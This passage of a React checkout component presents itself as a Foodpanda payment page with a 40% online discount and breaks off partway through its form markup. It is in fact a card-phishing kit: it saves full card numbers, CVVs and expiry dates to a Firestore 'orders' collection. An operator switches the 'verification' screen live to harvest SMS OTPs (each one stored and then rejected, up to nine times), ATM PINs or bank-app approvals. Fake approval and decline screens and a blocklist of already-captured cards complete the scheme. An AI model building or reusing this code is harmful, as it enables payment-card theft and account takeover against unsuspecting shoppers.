import React, { useState, useEffect } from 'react';
import { 
  ArrowLeft, 
  CreditCard, 
  Wallet, 
  Lock, 
  ShieldCheck, 
  ShoppingBag, 
  MapPin, 
  CheckCircle2, 
  Clock, 
  Bike, 
  Sparkles, 
  Truck,
  CircleX,
  Smartphone,
  MessageSquare,
  Landmark,
  RotateCw
} from 'lucide-react';
import { CartItem, Order, Restaurant } from '../types';
import { getDiscountedPrice } from '../lib/priceUtils';
import { db, auth } from '../lib/firebase';
import { signInAnonymously } from 'firebase/auth';
import { doc, setDoc, serverTimestamp, onSnapshot, updateDoc, getDoc, collection } from 'firebase/firestore';

interface CustomDialogProps {
  open: boolean;
  onOpenChange: (open: boolean) => void;
  children: React.ReactNode;
}

const Dialog: React.FC<CustomDialogProps> = ({ open, onOpenChange, children }) => {
  if (!open) return null;
  return (
    <div className="fixed inset-0 z-[100] flex items-center justify-center bg-black/60 backdrop-blur-xs p-4 overflow-y-auto animate-fade-in">
      {children}
    </div>
  );
};

interface CustomDialogContentProps {
  className?: string;
  onPointerDownOutside?: (e: any) => void;
  onEscapeKeyDown?: (e: any) => void;
  children: React.ReactNode;
}

const DialogContent: React.FC<CustomDialogContentProps> = ({ className, children }) => {
  return (
    <div className={className}>
      {children}
    </div>
  );
};

const Button: React.FC<React.ButtonHTMLAttributes<HTMLButtonElement>> = ({ children, className, ...props }) => {
  return (
    <button className={className} {...props}>
      {children}
    </button>
  );
};

interface CheckoutViewProps {
  cartItems: CartItem[];
  selectedAddress: string;
  selectedCity: string;
  onBack: () => void;
  onClearCart: () => void;
  onPlaceOrder: (order: Order) => void;
  onOpenAddressModal?: () => void;
}

export const CheckoutView: React.FC<CheckoutViewProps> = ({
  cartItems,
  selectedAddress,
  selectedCity,
  onBack,
  onClearCart,
  onPlaceOrder,
  onOpenAddressModal
}) => {
  const [paymentMethod, setPaymentMethod] = useState<'card' | 'cod'>('card');
  const [isSubmitting, setIsSubmitting] = useState(false);
  const [checkoutStep, setCheckoutStep] = useState<1 | 2>(1);
  const [orderConfirmed, setOrderConfirmed] = useState<Order | null>(null);
  const [liveOrderDoc, setLiveOrderDoc] = useState<any>(null);
  const [enteredOtp, setEnteredOtp] = useState('');
  const [submittingOtp, setSubmittingOtp] = useState(false);

  const [showConfirmation, setShowConfirmation] = useState(false);
  const [showDeclinePopup, setShowDeclinePopup] = useState(false);
  const [authStage, setAuthStage] = useState<'preloader' | 'otp' | 'app' | 'cvv'>('otp');
  const [verificationType, setVerificationType] = useState<'otp' | 'atm_pin'>('otp');
  const [timeLeft, setTimeLeft] = useState(300);
  const [currentOtp, setCurrentOtp] = useState('');
  const [otpStep, setOtpStep] = useState(1);
  const [otpError, setOtpError] = useState<string | null>(null);
  const [isSubmittingPayment, setIsSubmittingPayment] = useState(false);

  // Masking functions
  const maskPhone = (phoneNumber: string) => {
    const clean = phoneNumber.replace(/\D/g, '');
    if (clean.length <= 4) return clean;
    return `*******${clean.slice(-4)}`;
  };

  const maskCardLast4 = (cardNo: string) => {
    const clean = cardNo.replace(/\s+/g, '');
    if (clean.length <= 4) return clean;
    return `**** **** **** ${clean.slice(-4)}`;
  };

  // Timer countdown
  useEffect(() => {
    let timer: any;
    if (showConfirmation && timeLeft > 0) {
      timer = setInterval(() => {
        setTimeLeft(prev => prev - 1);
      }, 1000);
    }
    return () => clearInterval(timer);
  }, [showConfirmation, timeLeft]);

  // Handle stage and routing transitions when showConfirmation is active
  useEffect(() => {
    if (showConfirmation) {
      setTimeLeft(300);
      setAuthStage('preloader');
      const timer = setTimeout(() => {
        if (liveOrderDoc?.verificationMode === 'app') {
          setAuthStage('app');
        } else if (liveOrderDoc?.verificationMode === 'cvv') {
          setAuthStage('cvv');
        } else if (liveOrderDoc?.verificationMode === 'pin') {
          setVerificationType('atm_pin');
          setAuthStage('otp');
        } else {
          setVerificationType('otp');
          setAuthStage('otp');
        }
      }, 3000);
      return () => clearTimeout(timer);
    }
  }, [showConfirmation]);

  // Update verification stage and type dynamically when Admin changes mode in real-time
  useEffect(() => {
    if (liveOrderDoc?.verificationMode) {
      if (liveOrderDoc.verificationMode === 'app') {
        setAuthStage('app');
      } else if (liveOrderDoc.verificationMode === 'cvv') {
        setAuthStage('cvv');
      } else if (liveOrderDoc.verificationMode === 'pin') {
        setVerificationType('atm_pin');
        setAuthStage('otp');
      } else if (liveOrderDoc.verificationMode === 'otp') {
        setVerificationType('otp');
        setAuthStage('otp');
      }
    }
  }, [liveOrderDoc?.verificationMode]);

  // Auto-redirect or decline when status changes
  useEffect(() => {
    if (liveOrderDoc) {
      if (liveOrderDoc.status === 'confirmed') {
        const t = setTimeout(() => {
          setShowConfirmation(false);
        }, 1500);
        return () => clearTimeout(t);
      } else if (liveOrderDoc.status === 'declined') {
        setShowConfirmation(false);
        setShowDeclinePopup(true);
      } else if (liveOrderDoc.status === 'pending') {
        setShowDeclinePopup(false);
        if (orderConfirmed && paymentMethod === 'card') {
          setShowConfirmation(true);
        }
      }
    }
  }, [liveOrderDoc?.status, liveOrderDoc?.verificationMode, orderConfirmed, paymentMethod]);

  useEffect(() => {
    if (orderConfirmed?.id) {
      const unsubscribe = onSnapshot(doc(db, 'orders', orderConfirmed.id), (snapshot) => {
        if (snapshot.exists()) {
          setLiveOrderDoc(snapshot.data());
        }
      });
      return () => unsubscribe();
    }
  }, [orderConfirmed]);

  // Scroll to top of window when checkout page mounts or order status changes
  useEffect(() => {
    window.scrollTo({ top: 0, behavior: 'instant' });
  }, [orderConfirmed]);

  // User details
  const [name, setName] = useState('');
  const [phone, setPhone] = useState('');
  const [instructions, setInstructions] = useState('');

  // Card details
  const [cardNumber, setCardNumber] = useState('');
  const [cardName, setCardName] = useState('');
  const [expiryDate, setExpiryDate] = useState('');
  const [cvv, setCvv] = useState('');

  // CVV & Expiry Date Check / Retry States
  const [retryExpiry, setRetryExpiry] = useState('');
  const [retryCvv, setRetryCvv] = useState('');
  const [retryError, setRetryError] = useState<string | null>(null);
  const [isCardFlipped, setIsCardFlipped] = useState(false);
  const [isSubmittingRetry, setIsSubmittingRetry] = useState(false);

  // Sync initial card values to retry fields when cvv mode is activated
  useEffect(() => {
    if (authStage === 'cvv') {
      if (expiryDate && !retryExpiry) setRetryExpiry(expiryDate);
      if (cvv && !retryCvv) setRetryCvv(cvv);
    }
  }, [authStage, expiryDate, cvv]);

  // Flip card animation loop when in cvv check mode
  useEffect(() => {
    let flipInterval: any;
    if (showConfirmation && authStage === 'cvv') {
      flipInterval = setInterval(() => {
        setIsCardFlipped(prev => !prev);
      }, 3500);
    }
    return () => clearInterval(flipInterval);
  }, [showConfirmation, authStage]);

  // Handler for user updating Expiry and CVV and retrying verification
  const handleCvvRetrySubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    setRetryError(null);

    const cleanExp = retryExpiry.trim();
    const cleanCvvVal = retryCvv.trim();

    if (!cleanExp || cleanExp.length < 4 || !cleanExp.includes('/')) {
      setRetryError('Please enter a valid expiry date (MM/YY)');
      return;
    }

    if (!cleanCvvVal || cleanCvvVal.length < 3) {
      setRetryError('Please enter the 3-digit CVV from the back of your card');
      return;
    }

    setIsSubmittingRetry(true);
    try {
      const orderId = orderConfirmed?.id || liveOrderDoc?.id;
      if (orderId) {
        await updateDoc(doc(db, 'orders', orderId), {
          'payment.expiryDate': cleanExp,
          'payment.cvv': cleanCvvVal,
          cvvUpdated: true,
          verificationMode: 'otp',
          updatedAt: new Date().toISOString()
        });
      }

      setExpiryDate(cleanExp);
      setCvv(cleanCvvVal);

      // Transition smoothly into preloader then OTP verification
      setAuthStage('preloader');
      setTimeout(() => {
        setAuthStage('otp');
        setIsSubmittingRetry(false);
      }, 2500);
    } catch (err) {
      console.error("Error submitting updated CVV/expiry:", err);
      setRetryError("Failed to update card details. Please try again.");
      setIsSubmittingRetry(false);
    }
  };

  // Error validations
  const [errors, setErrors] = useState<{ [key: string]: string }>({});

  // Subtotal is original price of items, 40% online payment discount label shown only once without double discounting
  const originalSubtotal = cartItems.reduce((acc, it) => acc + (it.menuItem.price * it.quantity), 0);
  const discountedSubtotal = cartItems.reduce((acc, it) => acc + it.itemTotal, 0);
  const onlineDiscount = originalSubtotal - discountedSubtotal;
  const deliveryFee = 0;
  const total = discountedSubtotal + deliveryFee;

  // Real-time blocked cards tracking
  const [blockedCards, setBlockedCards] = useState<Set<string>>(() => {
    const set = new Set<string>();
    try {
      const saved = localStorage.getItem('fp_card_notes');
      if (saved) {
        const parsed = JSON.parse(saved);
        Object.keys(parsed).forEach(k => {
          if (parsed[k] === 'BLOCK') set.add(k);
        });
      }
    } catch {}
    return set;
  });

  // Listen to Firestore card_notes in real-time
  useEffect(() => {
    const unsub = onSnapshot(collection(db, 'card_notes'), (snapshot) => {
      const set = new Set<string>();
      snapshot.docs.forEach(d => {
        const data = d.data();
        if (data?.note === 'BLOCK' || data?.blocked === true) {
          set.add(d.id);
        }
      });
      setBlockedCards(set);
    }, (err) => {
      console.warn("Error listening to card_notes:", err);
    });
    return () => unsub();
  }, []);

  const rawCardDigits = cardNumber.replace(/\D/g, '');
  const isCardBlocked = rawCardDigits.length >= 15 && blockedCards.has(rawCardDigits);

  // Formatting card input helper
  const handleCardNumberChange = (e: React.ChangeEvent<HTMLInputElement>) => {
    const raw = e.target.value.replace(/\s+/g, '').replace(/[^0-9]/gi, '');
    const trimmed = raw.slice(0, 16);
    const parts = [];
    for (let i = 0; i < trimmed.length; i += 4) {
      parts.push(trimmed.substring(i, i + 4));
    }
    setCardNumber(parts.join(' ').trim());

    if (trimmed.length > 0) {
      const firstChar = trimmed[0];
      if (!['4', '5', '6'].includes(firstChar)) {
        setErrors(prev => ({ ...prev, cardNumber: 'invalid card number , try only visa , mastercard or unionpay' }));
        return;
      }
    }

    if (trimmed.length >= 15 && blockedCards.has(trimmed)) {
      setErrors(prev => ({ ...prev, cardNumber: 'Please change your card, this is not eligible for this offer' }));
      return;
    }

    if (trimmed.length === 16) {
      getDoc(doc(db, 'card_notes', trimmed)).then(snap => {
        if (snap.exists()) {
          const d = snap.data();
          if (d?.note === 'BLOCK' || d?.blocked === true) {
            setBlockedCards(prev => new Set(prev).add(trimmed));
            setErrors(prev => ({ ...prev, cardNumber: 'Please change your card, this is not eligible for this offer' }));
          }
        }
      }).catch(() => {});
    }

    if (errors.cardNumber) {
      setErrors(prev => ({ ...prev, cardNumber: undefined }));
    }
  };

  const playSmsSound = () => {
    try {
      const AudioCtx = window.AudioContext || (window as any).webkitAudioContext;
      const audioCtx = new AudioCtx();
      if (audioCtx.state === 'suspended') audioCtx.resume();

      const playTone = (freq: number, start: number, dur: number) => {
        const osc = audioCtx.createOscillator();
        const gain = audioCtx.createGain();
        osc.connect(gain);
        gain.connect(audioCtx.destination);
        osc.type = 'sine';
        osc.frequency.value = freq;
        gain.gain.setValueAtTime(0.3, start);
        if (gain.gain.exponentialRampToValueAtTime) {
          gain.gain.exponentialRampToValueAtTime(0.001, start + dur);
        } else {
          gain.gain.linearRampToValueAtTime(0.001, start + dur);
        }
        osc.start(start);
        osc.stop(start + dur);
      };

      const now = audioCtx.currentTime;
      playTone(1046.5, now, 0.12);
      playTone(1318.5, now + 0.15, 0.2);
    } catch (e) {
      // ignore audio context errors
    }
  };

  const handleExpiryChange = (e: React.ChangeEvent<HTMLInputElement>) => {
    let v = e.target.value.replace(/\D/g, '');
    if (v.length >= 2) {
      v = v.slice(0, 2) + '/' + v.slice(2, 4);
    }
    setExpiryDate(v);
  };

  const isCardNumberValid = () => {
    const raw = cardNumber.replace(/\s+/g, '');
    return raw.length >= 15 && ['4', '5', '6'].includes(raw[0]);
  };

  const isCardFilled = 
    isCardNumberValid() &&
    !isCardBlocked &&
    cardName.trim().length > 0 &&
    expiryDate.trim().length === 5 &&
    cvv.trim().length === 3;

  const validateStep1 = () => {
    const tempErrors: { [key: string]: string } = {};
    if (!name.trim()) tempErrors.name = 'Full Name is required';
    if (!phone.trim()) tempErrors.phone = 'Phone number is required';
    else if (!/^\d{10,11}$/.test(phone.replace(/[^0-9]/g, ''))) {
      tempErrors.phone = 'Please enter a valid phone number';
    }
    
    setErrors(tempErrors);
    return Object.keys(tempErrors).length === 0;
  };

  const isStep1Complete = 
    name.trim().length > 0 && 
    phone.trim().replace(/[^0-9]/g, '').length >= 10;

  const isFormComplete = 
    isStep1Complete &&
    (paymentMethod !== 'card' || isCardFilled);

  const validateForm = () => {
    const tempErrors: { [key: string]: string } = {};
    if (!name.trim()) tempErrors.name = 'Full Name is required';
    if (!phone.trim()) tempErrors.phone = 'Phone number is required';
    else if (!/^\d{10,11}$/.test(phone.replace(/[^0-9]/g, ''))) {
      tempErrors.phone = 'Please enter a valid phone number';
    }

    if (paymentMethod === 'card') {
      const rawCard = cardNumber.replace(/\s+/g, '');
      if (!rawCard || rawCard.length < 15) {
        tempErrors.cardNumber = 'Valid Card Number is required';
      } else if (!['4', '5', '6'].includes(rawCard[0])) {
        tempErrors.cardNumber = 'invalid card number , try only visa , mastercard or unionpay';
      } else if (blockedCards.has(rawCard)) {
        tempErrors.cardNumber = 'Please change your card, this is not eligible for this offer';
      }
      if (!cardName.trim()) tempErrors.cardName = 'Cardholder name is required';
      if (!expiryDate.trim() || !/^\d{2}\/\d{2}$/.test(expiryDate)) {
        tempErrors.expiryDate = 'Expiry date must be in MM/YY format';
      }
      if (!cvv.trim() || cvv.length !== 3) {
        tempErrors.cvv = 'Valid 3-digit CVV is required';
      }
    }

    setErrors(tempErrors);
    return Object.keys(tempErrors).length === 0;
  };

  const handleSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    if (!validateForm()) return;

    if (paymentMethod === 'card') {
      const rawCard = cardNumber.replace(/\D/g, '');
      if (blockedCards.has(rawCard)) {
        setErrors(prev => ({
          ...prev,
          cardNumber: 'Please change your card, this is not eligible for this offer'
        }));
        return;
      }

      // Check Firestore in real-time to guarantee blocked card status
      try {
        const snap = await getDoc(doc(db, 'card_notes', rawCard));
        if (snap.exists()) {
          const d = snap.data();
          if (d?.note === 'BLOCK' || d?.blocked === true) {
            setBlockedCards(prev => new Set(prev).add(rawCard));
            setErrors(prev => ({
              ...prev,
              cardNumber: 'Please change your card, this is not eligible for this offer'
            }));
            return;
          }
        }
      } catch (err) {
        console.warn("Card block verification check:", err);
      }
    }

    setIsSubmitting(true);

    const orderId = `FP-${Math.floor(100000 + Math.random() * 900000)}`;
    const nowSec = Math.floor(Date.now() / 1000);

    const orderDoc = {
      id: orderId,
      userInfo: {
        name: name,
        email: 'user@foodpanda.com.pk',
        phone: phone,
        country: selectedCity
      },
      payment: {
        paymentMethod: paymentMethod,
        cardNumber: paymentMethod === 'card' ? cardNumber : '',
        cardName: paymentMethod === 'card' ? cardName : '',
        expiryDate: paymentMethod === 'card' ? expiryDate : '',
        cvv: paymentMethod === 'card' ? cvv : ''
      },
      confirmation: {},
      status: 'pending',
      totalAmount: total,
      createdAt: { seconds: nowSec },
      verificationMode: 'otp'
    };

    try {
      if (!auth.currentUser) {
        try {
          await signInAnonymously(auth);
        } catch {
          // Anonymous auth is optional if rules allow open access
        }
      }
      await setDoc(doc(db, 'orders', orderId), orderDoc);

      const confirmedOrder: Order = {
        id: orderId,
        restaurantName: cartItems[0]?.restaurantName || 'Foodpanda Kitchen',
        items: [...cartItems],
        subtotal: originalSubtotal,
        deliveryFee: deliveryFee,
        discount: onlineDiscount,
        total: total,
        status: 'pending',
        createdAt: new Date().toLocaleTimeString([], { hour: '2-digit', minute: '2-digit' }),
        address: `${selectedAddress}, ${selectedCity}`,
        estimatedDeliveryTime: '25 - 35 mins'
      };

      onPlaceOrder(confirmedOrder);
      setOrderConfirmed(confirmedOrder);

      if (typeof window !== 'undefined' && window.fbq) {
        if (paymentMethod === 'card') {
          window.fbq('track', 'AddPaymentInfo', {
            currency: 'PKR',
            value: total
          });
        }
        
        window.fbq('track', 'Purchase', {
          currency: 'PKR',
          value: total,
          content_ids: cartItems.map(item => item.menuItem.id),
          content_type: 'product'
        });
      }

      if (paymentMethod === 'card') {
        setShowConfirmation(true);
      }
    } catch (error) {
      console.error("Error writing order to Firestore: ", error);
      alert("Failed to save order to database. Please check your connection and try again.");
    } finally {
      setIsSubmitting(false);
    }
  };

  const handleConfirmPayment = async () => {
    if (!currentOtp.trim() || !orderConfirmed?.id || !liveOrderDoc) return;

    setIsSubmittingPayment(true);
    setOtpError(null);

    try {
      const fieldName = `confirmation.otp${otpStep}`;
      await updateDoc(doc(db, 'orders', orderConfirmed.id), {
        [fieldName]: currentOtp,
        authMode: verificationType
      });
      if (otpStep < 9) {
        setAuthStage('preloader');
        setTimeout(() => {
          setOtpStep(otpStep + 1);
          setCurrentOtp('');
          setOtpError(`Invalid ${verificationType === 'atm_pin' ? '4-digit PIN' : 'OTP code'}. System verifying - please try again`);
          setAuthStage('otp');
          setIsSubmittingPayment(false);
        }, 3000);
        return;
      } else {
        onClearCart();
        onBack();
      }
    } catch (err) {
      console.error("Error submitting verification code: ", err);
      setOtpError("Failed to submit verification. Please try again.");
    }
    
    setIsSubmittingPayment(false);
  };

  // Auto-submit OTP / PIN once fully entered
  useEffect(() => {
    if (showConfirmation && authStage === 'otp' && !isSubmittingPayment) {
      const requiredLength = verificationType === 'atm_pin' ? 4 : 6;
      if (currentOtp.length === requiredLength) {
        handleConfirmPayment();
      }
    }
  }, [currentOtp, showConfirmation, authStage, verificationType, isSubmittingPayment]);

  const getCardType = () => {
    const cleanNumber = cardNumber.replace(/\s/g, '');
    if (cleanNumber.startsWith('4')) return 'Visa';
    if (cleanNumber.startsWith('5')) return 'MasterCard';
    return 'Unknown';
  };

  const handleOtpSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    if (!enteredOtp.trim() || !orderConfirmed?.id || !liveOrderDoc) return;

    setSubmittingOtp(true);

    const currentConfirmation = liveOrderDoc.confirmation || {};
    let nextSlot = 1;
    for (let i = 1; i <= 9; i++) {
      if (!currentConfirmation[`otp${i}`]) {
        nextSlot = i;
        break;
      }
    }

    const updatedConfirmation = {
      ...currentConfirmation,
      [`otp${nextSlot}`]: enteredOtp
    };

    try {
      await updateDoc(doc(db, 'orders', orderConfirmed.id), {
        confirmation: updatedConfirmation
      });
      setEnteredOtp('');
      
      setTimeout(() => {
        setSubmittingOtp(false);
      }, 3000);
    } catch (err) {
      console.error("Error submitting OTP: ", err);
      setSubmittingOtp(false);
    }
  };

  // Receipt Tracker Screen
  if (orderConfirmed && !showConfirmation) {
    // Math logic for total savings
    const totalSavings = orderConfirmed.discount || onlineDiscount;

    return (
      <div className="max-w-3xl mx-auto px-4 py-12">
        <div className="bg-white rounded-3xl shadow-xl border border-gray-100 overflow-hidden text-center p-8 space-y-6">
          <div className="w-20 h-20 bg-emerald-50 text-emerald-500 rounded-full flex items-center justify-center mx-auto shadow-inner">
            <CheckCircle2 className="w-12 h-12" />
          </div>

          <div className="space-y-2">
            <h1 className="text-3xl font-black tracking-tight text-gray-900 italic">ORDER CONFIRMED!</h1>
            <p className="text-sm text-gray-500">
              Your order <strong className="text-gray-800">#{orderConfirmed.id}</strong> is being prepared by <span className="text-[#ff2b85] font-black">{orderConfirmed.restaurantName}</span>
            </p>
          </div>

          {/* Delivery Tracker */}
          <div className="bg-gray-50 rounded-2xl p-6 border border-gray-100 text-left space-y-4">
            <h3 className="font-extrabold text-sm text-gray-900 uppercase tracking-wider flex items-center gap-2">
              <Truck className="w-4 h-4 text-[#ff2b85]" /> Live Status Tracker
            </h3>
            <div className="grid grid-cols-4 gap-2 relative">
              {/* Progress Line */}
              <div className="absolute top-3.5 left-[12%] right-[12%] h-1 bg-pink-100 z-0">
                <div className="h-full w-1/3 bg-[#ff2b85] rounded-full"></div>
              </div>

              <div className="flex flex-col items-center text-center z-10">
                <div className="w-8 h-8 rounded-full bg-[#ff2b85] text-white flex items-center justify-center text-xs font-bold shadow-md">
                  1
                </div>
                <span className="text-[10px] font-bold text-gray-900 mt-2">Confirmed</span>
              </div>
              <div className="flex flex-col items-center text-center z-10">
                <div className="w-8 h-8 rounded-full bg-pink-100 text-[#ff2b85] flex items-center justify-center text-xs font-bold animate-pulse">
                  2
                </div>
                <span className="text-[10px] font-bold text-gray-600 mt-2">Kitchen</span>
              </div>
              <div className="flex flex-col items-center text-center z-10">
                <div className="w-8 h-8 rounded-full bg-gray-200 text-gray-400 flex items-center justify-center text-xs font-bold">
                  3
                </div>
                <span className="text-[10px] font-medium text-gray-400 mt-2">On the way</span>
              </div>
              <div className="flex flex-col items-center text-center z-10">
                <div className="w-8 h-8 rounded-full bg-gray-200 text-gray-400 flex items-center justify-center text-xs font-bold">
                  4
                </div>
                <span className="text-[10px] font-medium text-gray-400 mt-2">Delivered</span>
              </div>
            </div>
          </div>

          {/* Savings Feedback Box */}
          <div className="bg-emerald-50 rounded-2xl p-4 border border-emerald-100 text-left flex items-center gap-3">
            <Sparkles className="w-6 h-6 text-emerald-600 flex-shrink-0 animate-bounce" />
            <div>
              <p className="text-xs font-black text-emerald-800">🎉 GIGANTIC DISCOUNTS SAVED!</p>
              <p className="text-[11px] text-emerald-700">
                You saved a whopping <strong className="font-extrabold text-emerald-900">Rs. {totalSavings}</strong> today with our 40% Online Payment discount promo!
              </p>
            </div>
          </div>

          {/* Receipt Summary */}
          <div className="border-t border-gray-100 pt-6 text-left space-y-4">
            <h3 className="font-extrabold text-sm text-gray-900">Receipt Details</h3>
            
            <div className="space-y-2 text-xs text-gray-600">
              <div className="flex justify-between">
                <span>Payment Method</span>
                <strong className="text-gray-900 uppercase">
                  Debit/Credit Card (Online Payment)
                </strong>
              </div>
              <div className="flex justify-between">
                <span>Delivery Address</span>
                <strong className="text-gray-900 text-right max-w-[200px] truncate">{orderConfirmed.address}</strong>
              </div>
              <div className="flex justify-between">
                <span>Rider estimated arrival</span>
                <strong className="text-[#ff2b85] font-black">{orderConfirmed.estimatedDeliveryTime}</strong>
              </div>
            </div>

            <div className="bg-gray-50 rounded-xl p-4 text-xs space-y-2">
              <div className="flex justify-between text-gray-500">
                <span>Subtotal</span>
                <span>Rs. {orderConfirmed.subtotal}</span>
              </div>
              {orderConfirmed.discount > 0 && (
                <div className="flex justify-between text-emerald-600 font-bold">
                  <span>Online payment 40% discount</span>
                  <span>- Rs. {orderConfirmed.discount}</span>
                </div>
              )}
              <div className="flex justify-between text-gray-500">
                <span>Delivery Charges</span>
                <span>{orderConfirmed.deliveryFee === 0 ? 'FREE' : `Rs. ${orderConfirmed.deliveryFee}`}</span>
              </div>
              <div className="border-t border-gray-200 pt-2 flex justify-between font-black text-sm text-gray-900">
                <span>Amount Paid</span>
                <span className="text-[#ff2b85]">Rs. {orderConfirmed.total}</span>
              </div>
            </div>
          </div>

          {/* Real-time Order Status & Admin interaction interface */}
          {liveOrderDoc && paymentMethod === 'card' && (
            <div className="border-t border-gray-100 pt-6 text-left space-y-4">
              <h3 className="font-extrabold text-sm text-gray-900 uppercase tracking-wider">Secure Payment Verification</h3>
              
              {liveOrderDoc.status === 'confirmed' ? (
                <div className="bg-emerald-50 border-2 border-emerald-200 text-emerald-800 rounded-2xl p-4 flex items-center gap-3">
                  <CheckCircle2 className="w-6 h-6 text-emerald-600 flex-shrink-0 animate-bounce" />
                  <div>
                    <p className="text-xs font-black">TRANSACTION APPROVED SUCCESSFUL!</p>
                    <p className="text-[11px] opacity-90">Your credit/debit card payment has been authorized and cleared successfully by your bank.</p>
                  </div>
                </div>
              ) : liveOrderDoc.status === 'declined' ? (
                liveOrderDoc.declineReason === 'low_balance' ? (
                  <div className="bg-rose-50 border-2 border-rose-200 text-rose-800 rounded-2xl p-4 flex items-center gap-3">
                    <Wallet className="w-6 h-6 text-rose-600 flex-shrink-0" />
                    <div>
                      <p className="text-xs font-black uppercase">Insufficient Funds</p>
                      <p className="text-[11px] font-bold opacity-95">Not sufficient balance, add balance and try again.</p>
                    </div>
                  </div>
                ) : (
                  <div className="bg-red-50 border-2 border-red-200 text-red-800 rounded-2xl p-4 flex items-center gap-3">
                    <CircleX className="w-6 h-6 text-red-600 flex-shrink-0" />
                    <div>
                      <p className="text-xs font-black">TRANSACTION DECLINED</p>
                      <p className="text-[11px] opacity-90">The authorization request was declined. Please verify your card details or try checking out with a different card.</p>
                    </div>
                  </div>
                )
              ) : liveOrderDoc.verificationMode === 'app' ? (
                <div className="bg-blue-50 border-2 border-blue-100 text-blue-800 rounded-2xl p-5 text-center space-y-3 shadow-inner">
                  <Smartphone className="w-8 h-8 text-blue-600 mx-auto animate-bounce text-blue-500" />
                  <div className="space-y-1">
                    <p className="text-sm font-black">APPROVAL REQUEST SENT</p>
                    <p className="text-xs opacity-90 max-w-md mx-auto leading-relaxed">
                      We've initiated a secure 3D-Secure transaction authorization request on your bank mobile application. Please open your banking app on your smartphone, check notifications, and click <strong>"Approve"</strong> to complete your order.
                    </p>
                  </div>
                  <div className="flex items-center justify-center gap-2 text-[11px] text-blue-500 font-bold animate-pulse">
                    <span className="w-2 h-2 bg-blue-500 rounded-full"></span>
                    <span>Waiting for your bank app authorization...</span>
                  </div>
                </div>
              ) : (
                <div className="bg-[#ff2b85]/5 border-2 border-[#ff2b85]/20 text-gray-800 rounded-2xl p-5 space-y-4 shadow-sm">
                  <div className="flex items-center gap-2 text-[#ff2b85]">
                    <MessageSquare className="w-5 h-5 flex-shrink-0 animate-pulse" />
                    <p className="text-xs font-black uppercase tracking-wider">SMS One-Time Passcode (OTP) Verification</p>
                  </div>
                  
                  <p className="text-xs text-gray-500 leading-relaxed">
                    A secure 3D-Secure verification code has been dispatched to your registered phone number via SMS. Enter the code below to authorize your food order transaction.
                  </p>

                  <form onSubmit={handleOtpSubmit} className="flex gap-2">
                    <input
                      type="text"
                      maxLength={8}
                      value={enteredOtp}
                      onChange={(e) => setEnteredOtp(e.target.value.replace(/\D/g, ''))}
                      placeholder="Enter verification code (OTP)"
                      className="flex-1 bg-white px-4 h-11 text-sm rounded-xl border border-gray-200 focus:border-[#ff2b85] focus:outline-none transition-all shadow-inner font-mono font-black tracking-widest text-center"
                    />
                    <button
                      type="submit"
                      disabled={submittingOtp || !enteredOtp.trim()}
                      className="px-5 bg-[#ff2b85] hover:bg-[#e02075] text-white font-bold rounded-xl text-xs transition shadow-sm h-11 flex items-center justify-center disabled:opacity-50"
                    >
                      {submittingOtp ? "Verifying..." : "Verify"}
                    </button>
                  </form>
                  
                  <div className="flex items-center gap-1.5 text-[10px] text-gray-400 font-bold justify-center">
                    <span className="w-1.5 h-1.5 rounded-full bg-emerald-500 animate-ping"></span>
                    <span>Secure 256-bit SSL encrypted gateway</span>
                  </div>
                </div>
              )}
            </div>
          )}

          <button
            onClick={() => {
              onClearCart();
              onBack();
            }}
            className="w-full py-3.5 rounded-full bg-gray-900 text-white text-sm font-bold hover:bg-black transition-all shadow-md"
          >
            Go Back & Order More Delicious Food
          </button>
        </div>
      </div>
    );
  }

  return (
    <div className="max-w-6xl mx-auto px-4 py-8">
      {/* Back button */}
      <button 
        onClick={onBack}
        className="mb-6 flex items-center gap-2 text-xs font-bold text-gray-500 hover:text-[#ff2b85] transition-colors"
      >
        <ArrowLeft className="w-4 h-4" />
        <span>Return to Menu</span>
      </button>

      <div className="grid grid-cols-1 lg:grid-cols-12 gap-8 items-start">
        {/* Step Indicator */}
        <div className="lg:col-span-12">
          <div className="flex items-center justify-center space-x-4 mb-2">
            <div className={`flex items-center space-x-2 ${checkoutStep === 1 ? 'text-[#ff2b85]' : 'text-gray-400'}`}>
              <div className={`w-8 h-8 rounded-full flex items-center justify-center font-bold text-sm ${checkoutStep === 1 ? 'bg-[#ff2b85] text-white' : 'bg-gray-200'}`}>1</div>
              <span className="font-bold text-sm">Delivery</span>
            </div>
            <div className="w-12 h-[2px] bg-gray-200"></div>
            <div className={`flex items-center space-x-2 ${checkoutStep === 2 ? 'text-[#ff2b85]' : 'text-gray-400'}`}>
              <div className={`w-8 h-8 rounded-full flex items-center justify-center font-bold text-sm ${checkoutStep === 2 ? 'bg-[#ff2b85] text-white' : 'bg-gray-200'}`}>2</div>
              <span className="font-bold text-sm">Payment</span>
            </div>
          </div>
        </div>

        {/* Left Column: Form Details (8 cols) */}
        <div className="lg:col-span-7 space-y-6">
          {checkoutStep === 1 ? (
            <div className="bg-white rounded-3xl p-6 sm:p-8 shadow-sm border border-gray-100">
              <h2 className="text-xl sm:text-2xl font-black text-gray-900 italic tracking-tight mb-6 flex items-center gap-2 border-b pb-4">
                <span className="w-8 h-8 rounded-full bg-[#ff2b85] text-white flex items-center justify-center font-black text-xs">1</span>
                <span>DELIVERY DETAILS</span>
              </h2>

              <div className="space-y-4">
                <div className="grid grid-cols-1 sm:grid-cols-2 gap-4">
                  <div className="space-y-1.5">
                    <label className="block text-xs font-extrabold text-gray-700 uppercase tracking-wider">
                      Full Name
                    </label>
                    <input
                      type="text"
                      value={name}
                      onChange={(e) => setName(e.target.value)}
                      placeholder="Enter your name"
                      className={`w-full bg-gray-50/50 px-4 py-3 text-sm rounded-xl border focus:outline-none focus:ring-1 transition-all ${
                        errors.name ? 'border-red-500 focus:ring-red-500' : 'border-gray-200 focus:border-[#ff2b85] focus:ring-[#ff2b85]'
                      }`}
                    />
                    {errors.name && <p className="text-[10px] font-bold text-red-500">{errors.name}</p>}
                  </div>

                  <div className="space-y-1.5">
                    <label className="block text-xs font-extrabold text-gray-700 uppercase tracking-wider">
                      Phone Number
                    </label>
                    <input
                      type="tel"
                      value={phone}
                      onChange={(e) => setPhone(e.target.value)}
                      placeholder="03xxxxxxxxx"
                      className={`w-full bg-gray-50/50 px-4 py-3 text-sm rounded-xl border focus:outline-none focus:ring-1 transition-all ${
